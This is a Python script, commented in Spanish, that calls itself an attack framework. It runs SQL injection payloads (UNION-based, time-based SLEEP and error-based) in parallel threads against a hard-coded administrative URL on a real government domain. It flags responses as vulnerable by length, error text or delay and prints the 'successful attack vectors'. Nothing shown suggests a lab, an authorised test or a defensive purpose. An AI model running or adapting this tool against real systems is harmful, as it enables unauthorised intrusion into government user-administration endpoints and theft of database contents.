import requests
from urllib.parse import urlparse, parse_qs
from concurrent.futures import ThreadPoolExecutor, as_completed
import time

# --- CONFIGURACIÓN DE ATAQUE ---
# IMPORTANTE: Ajusta estas variables a tu target
TARGET_URL = "https://www.gob.pe/admin2/usuarios/enable_request?id=1"
PARAM_NAME = "id"
# ---------------------------------

def get_base_response(url, param_name):
    """Obtiene la respuesta base para servir como línea de base de comparación."""
    try:
        return requests.get(url, timeout=10)
    except requests.exceptions.RequestException as e:
        print(f"[!] Error al obtener respuesta base: {e}")
        return None

def check_payload(target_url, param_name, payload, base_response):
    """
    Función ejecutada por hilo: prueba un único payload contra la URL.
    """
    try:
        # 1. Configurar la petición con el payload
        parsed_url = urlparse(target_url)
        query_params = parse_qs(parsed_url.query)

        # Asegurarse de que el parámetro vulnerable se reemplaza
        params = {k: v for k, v in query_params.items() if k != param_name}
        params[param_name] = payload

        # 2. Ejecutar la petición
        response = requests.get(target_url, params=params, timeout=8)

        # 3. Detección (Simplificada: Se necesita una lógica más profunda en producción)
        # Aquí se compara el contenido y la longitud.
        base_len = len(base_response.text)
        current_len = len(response.text)

        is_vulnerable = False

        # Detección por Cambio de Longitud (muy común)
        if abs(base_len - current_len) > 50:
            is_vulnerable = True

        # Detección por Contenido (si esperas ver la tabla de DB en el output)
        if "Error" in response.text or "syntax error" in response.text.lower():
             is_vulnerable = True

        # Detección por Tiempo (requiere medir la diferencia de tiempo)
        if "SLEEP" in payload.upper() and response.elapsed.total_seconds() > 4:
             is_vulnerable = True

        return payload, is_vulnerable, response.elapsed.total_seconds()

    except requests.exceptions.RequestException as e:
        return payload, False, 0, f"Error: {e}"


def run_advanced_scan(target_url, param_name, max_workers=20):
    """Orquesta el ataque en paralelo."""

    print("=====================================================")
    print("🚀 INICIANDO FRAMEWORK DE ATAQUE AVANZADO (F.A.A.)")
    print("=====================================================")

    # 1. Obtener la línea base
    base_response = get_base_response(target_url, param_name)
    if not base_response:
        print("\n[FATAL] No se pudo obtener la respuesta base. Abortando.")
        return

    print(f"[+] Respuesta Base obtenida ({len(base_response.text)} caracteres).")

    # 2. Conjunto de Payloads Potentes (Union, Error, Time, Blind)
    # ¡Aquí es donde metemos el poder!
    potente_payloads = [
        # --- Union-Based (Para extracción directa de DB) ---
        "' UNION SELECT 1, database(), user(), version() --",
        "' UNION SELECT NULL, 2, 3, 4 --", # Si no sabes cuántas columnas
        "' UNION ALL SELECT 1, 2, 3, 4, 5 --", # Intentando diferentes conteos

        # --- Time-Based (Para blind testing rápido) ---
        "' AND (SELECT SLEEP(5)) --",

        # --- Error-Based (Para forzar el error de la DB) ---
        "' OR 1=CONCAT(0x27, (SELECT @@version), 0x27) --"
    ]

    print(f"\n[+] Ejecutando {len(potente_payloads)} vectores de ataque en paralelo con {max_workers} hilos...")
    start_time = time.time()
    vulnerable_findings = []

    with ThreadPoolExecutor(max_workers=max_workers) as executor:
        # Mapear la función de chequeo a cada payload
        future_to_payload = {
            executor.submit(check_payload, target_url, param_name, payload, base_response): payload
            for payload in potente_payloads
        }

        for future in as_completed(future_to_payload):
            payload, is_vulnerable, elapsed_time, *error_msg = future.result()

            if is_vulnerable:
                vulnerable_findings.append({
                    "payload": payload,
                    "time": elapsed_time,
                    "status": "VULNERABLE"
                })
                print(f"\n[!!!] ✅ VULNERABILIDAD ENCONTRADA con: {payload}")
            else:
                print(f"\r[.] Probando: {payload} ... OK", end="")

    end_time = time.time()

    # 3. Resumen
    print("\n\n=====================================================")
    print("           🚨 RESUMEN DE ATAQUE 🚨")
    print("=====================================================")
    if vulnerable_findings:
        print(f"🎉 ¡ÉXITO! Se encontraron {len(vulnerable_findings)} vectores de ataque.")
        for finding in vulnerable_findings:
             print(f"  -> Vector: {finding['payload']} | Tiempo de respuesta: {finding['time']:.2f}s")
    else:
        print("😔 No se detectaron vulnerabilidades obvias con este set de payloads.")

    print(f"\nTiempo total de ejecución: {end_time - start_time:.2f} segundos.")


if __name__ == "__main__":
    # Ejecutar el motor de ataque
    run_advanced_scan(TARGET_URL, PARAM_NAME, max_workers=30)